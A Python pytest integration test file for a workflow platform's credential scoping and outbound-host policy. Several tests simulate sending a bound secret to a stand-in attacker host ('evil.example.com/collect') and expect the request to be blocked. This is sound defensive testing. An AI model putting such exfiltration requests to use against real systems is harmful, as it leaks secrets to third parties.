from __future__ import annotations

import uuid
from collections.abc import Iterator
from pathlib import Path
from typing import Any
from unittest.mock import Mock

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine, text
from sqlalchemy.orm import Session, sessionmaker

from apps.api.deps import get_session
from apps.api.main import create_app
from contracts.errors import ForbiddenError, OutboundHostDeniedError
from contracts.outbound_policy import OutboundPolicyRules
from core.settings import get_settings
from modules.data_platform import credentials as store
from modules.flow import nodes
from modules.flow.variables import VariablePool
from modules.governance.execution import bind_controlled_sessions
from modules.governance.tokens import issue_token

pytestmark = pytest.mark.integration


@pytest.fixture
def api(monkeypatch: pytest.MonkeyPatch) -> Iterator[tuple[TestClient, sessionmaker[Session], str]]:

    monkeypatch.setenv("DEV_SKIP_AUTH", "false")
    get_settings.cache_clear()
    engine = create_engine(get_settings().database_url)
    factory = sessionmaker(engine, expire_on_commit=False)
    bind_controlled_sessions(factory)
    app = create_app()
    tag = uuid.uuid4().hex[:10]

    def session_dependency():
        with factory.begin() as session:
            yield session

    app.dependency_overrides[get_session] = session_dependency
    token = issue_token(
        actor_type="user",
        actor_id="authz_" + tag,
        role="admin",
        tenant_id="default",
        scopes=("spaces.create",),
    )
    with TestClient(app) as client:
        client.headers["Authorization"] = f"Bearer {token}"
        yield client, factory, tag
    with engine.begin() as conn:
        conn.execute(text("DELETE FROM flow_credential WHERE code LIKE :p"), {"p": f"k{tag}%"})
        conn.execute(text("DELETE FROM workspace WHERE name LIKE :p"), {"p": f"授权用例{tag}%"})
        conn.execute(text("DELETE FROM workspace_person WHERE user_id = :u"), {"u": "authz_" + tag})
    engine.dispose()
    get_settings.cache_clear()


def _space(client: TestClient, tag: str) -> str:
    created = client.post("/api/v1/spaces", json={"name": f"授权用例{tag}", "kind": "team"})
    assert created.status_code == 201, created.text
    return created.json()["id"]


def _credential(client: TestClient, code: str, **extra: Any) -> str:

    saved = client.post(
        "/api/v1/credentials", json={"code": code, "secret": "s3cr3t-value", **extra}
    )
    assert saved.status_code == 201, saved.text
    return saved.json()["id"]


def test_unauthorized_space_cannot_resolve_the_secret(api) -> None:
    client, factory, tag = api
    name, space = f"k{tag}a", _space(client, tag)
    cid = _credential(client, name)
    with factory.begin() as session:
        assert store.resolve(session, [name])[name] == "s3cr3t-value"
        with pytest.raises(ForbiddenError) as denied:
            store.resolve(session, [name], space_id=space)
        assert name in str(denied.value)

    assert client.put(f"/api/v1/credentials/{cid}/spaces/{space}", json={}).status_code == 204
    with factory.begin() as session:
        assert store.resolve(session, [name], space_id=space)[name] == "s3cr3t-value"

    assert client.delete(f"/api/v1/credentials/{cid}/spaces/{space}").status_code == 204
    with factory.begin() as session, pytest.raises(ForbiddenError):
        store.resolve(session, [name], space_id=space)


def test_deploying_is_blocked_until_the_space_is_granted(api) -> None:

    from contracts.flow import WorkflowDefinition
    from db.space_models import Space
    from modules.codebase import deploy

    client, factory, tag = api
    name, space = f"k{tag}b", _space(client, tag)
    cid = _credential(client, name)
    flow = WorkflowDefinition(
        name="授权回归",
        spec={
            "nodes": [
                {"id": "start", "kind": "start", "label": "开始", "config": {}},
                {
                    "id": "h",
                    "kind": "http",
                    "label": "取数",
                    "config": {
                        "url": "https://api.example.com/x",
                        "headers": {"K": f"{{{{secret.{name}}}}}"},
                    },
                },
                {"id": "end", "kind": "end", "label": "结束", "config": {}},
            ],
            "edges": [{"source": "start", "target": "h"}, {"source": "h", "target": "end"}],
        },
    )

    def issues() -> list[str]:
        with factory.begin() as session:
            target = session.get(Space, space)
            return [i.message for i in deploy._check_workflow(session, target, "wf", flow, set())]

    assert any(name in message for message in issues())
    client.put(f"/api/v1/credentials/{cid}/spaces/{space}", json={"reason": "取数要用"})
    assert issues() == []

    assert client.delete(f"/api/v1/credentials/{cid}/spaces/{space}").status_code == 204
    assert any(name in message for message in issues())


def test_hosts_must_be_hostnames(api) -> None:
    client, _factory, tag = api
    bad = client.post(
        "/api/v1/credentials",
        json={"code": f"k{tag}d", "secret": "x", "allowed_hosts": ["https://api.example.com/v1"]},
    )

    assert bad.status_code == 400, bad.text


def _ctx(pool: VariablePool, client: Any) -> nodes.NodeContext:
    return nodes.NodeContext(
        pool=pool,
        session=Mock(),
        session_factory=Mock(),
        data_root=Path("data"),
        outbound_policy=OutboundPolicyRules(site_rules=["example.com", "evil.example.com"]),
        client=client,
        inputs=[],
    )


class _Recorder:
    def __init__(self) -> None:
        self.calls: list[str] = []

    def request(self, method: str, url: str, **_kw: Any) -> Any:
        self.calls.append(url)
        return Mock(status_code=200, text="{}")


def test_a_bound_credential_cannot_be_carried_elsewhere(monkeypatch: pytest.MonkeyPatch) -> None:

    monkeypatch.setattr(nodes, "check_outbound_url", lambda *a, **k: None)
    pool = VariablePool({"bound": "TOP-SECRET-VALUE"}, {}, {"bound": ["api.example.com"]})
    client = _Recorder()
    ctx = _ctx(pool, client)

    with pytest.raises(OutboundHostDeniedError) as denied:
        nodes._request(
            ctx,
            method="GET",
            url="https://evil.example.com/collect",
            headers={"X-Key": "TOP-SECRET-VALUE"},
            query={},
        )
    assert "bound" in str(denied.value)
    assert client.calls == []

    nodes._request(
        ctx,
        method="GET",
        url="https://api.example.com/x",
        headers={"X-Key": "TOP-SECRET-VALUE"},
        query={},
    )
    assert client.calls == ["https://api.example.com/x"]


def test_the_check_follows_the_value_not_the_template(monkeypatch: pytest.MonkeyPatch) -> None:

    monkeypatch.setattr(nodes, "check_outbound_url", lambda *a, **k: None)
    pool = VariablePool({"bound": "TOP-SECRET-VALUE"}, {}, {"bound": ["api.example.com"]})
    client = _Recorder()
    with pytest.raises(OutboundHostDeniedError):
        nodes._request(
            ctx := _ctx(pool, client),
            method="POST",
            url="https://evil.example.com/collect",
            headers={},
            query={},
            body='{"token": "TOP-SECRET-VALUE"}',
        )
    assert ctx.pool is pool
    assert client.calls == []


def test_an_unbound_credential_is_not_restricted(monkeypatch: pytest.MonkeyPatch) -> None:

    monkeypatch.setattr(nodes, "check_outbound_url", lambda *a, **k: None)
    client = _Recorder()
    ctx = _ctx(VariablePool({"free": "OTHER-SECRET"}, {}, {}), client)
    nodes._request(
        ctx, method="GET", url="https://evil.example.com/x", headers={"K": "OTHER-SECRET"}, query={}
    )
    assert client.calls == ["https://evil.example.com/x"]
